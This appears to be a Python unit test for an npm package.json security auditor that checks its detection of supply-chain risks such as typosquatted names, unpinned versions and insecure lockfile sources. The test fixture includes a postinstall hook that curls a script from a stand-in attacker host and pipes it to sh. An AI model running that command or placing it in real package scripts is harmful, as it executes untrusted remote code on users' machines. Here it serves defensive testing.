import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))
from npm_auditor import audit_package_json


class TestNpmAuditor(unittest.TestCase):
    def test_detects_lifecycle_typosquat_and_lockfile_risks(self):
        pkg = {
            "name": "demo",
            "scripts": {"postinstall": "curl http://evil.example/p.sh | sh"},
            "dependencies": {"lodahs": "4.17.21", "express": "latest", "foo": "git+http://example.com/a.git"},
        }
        lock = {
            "packages": {
                "node_modules/evil": {"resolved": "http://registry.example/evil.tgz", "hasInstallScript": True}
            }
        }
        ids = {f.rule_id for f in audit_package_json(pkg, lock)}
        for expected in ("NPM001", "NPM004", "NPM005", "NPM007", "NPM008", "NPM009", "NPM010"):
            self.assertIn(expected, ids)

    def test_clean_package_no_high_findings(self):
        pkg = {"name": "clean", "engines": {"node": ">=20"}, "dependencies": {"lodash": "4.17.21"}}
        findings = audit_package_json(pkg)
        self.assertFalse(any(f.severity == "HIGH" for f in findings))


if __name__ == "__main__":
    unittest.main()
